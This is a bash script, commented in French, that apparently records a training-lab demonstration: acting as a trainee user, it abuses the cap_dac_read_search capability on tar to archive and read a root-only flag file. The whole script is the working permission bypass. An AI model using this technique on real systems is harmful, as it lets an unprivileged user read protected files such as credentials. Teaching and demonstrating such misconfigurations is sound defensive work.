#!/bin/bash
# Capture 04 — voie 3 : capacité cap_dac_read_search sur /usr/bin/tar.
set -uo pipefail
printf '\033[?25l'
echo
echo
echo '=== 12-562 · Voie 3 : capacite cap_dac_read_search sur tar ==='
runuser -u stagiaire -- bash -s <<'STAG' 2>&1
echo "Avant    : $(id)"
echo "Capacite : $(getcap /usr/bin/tar)"
echo "Flag     : /root/flag-soc.txt (600 root:root, /root en 700) — illisible directement"
echo
rm -f /tmp/root-flag.tar
echo 'Commande : tar -cf /tmp/root-flag.tar /root/flag-soc.txt'
/usr/bin/tar -cf /tmp/root-flag.tar /root/flag-soc.txt 2>/dev/null
echo "Archive  : $(stat -c '%s octets, %U:%G, mode %a' /tmp/root-flag.tar)"
echo -n 'Extrait  : '
/usr/bin/tar -xOf /tmp/root-flag.tar
rm -f /tmp/root-flag.tar
STAG
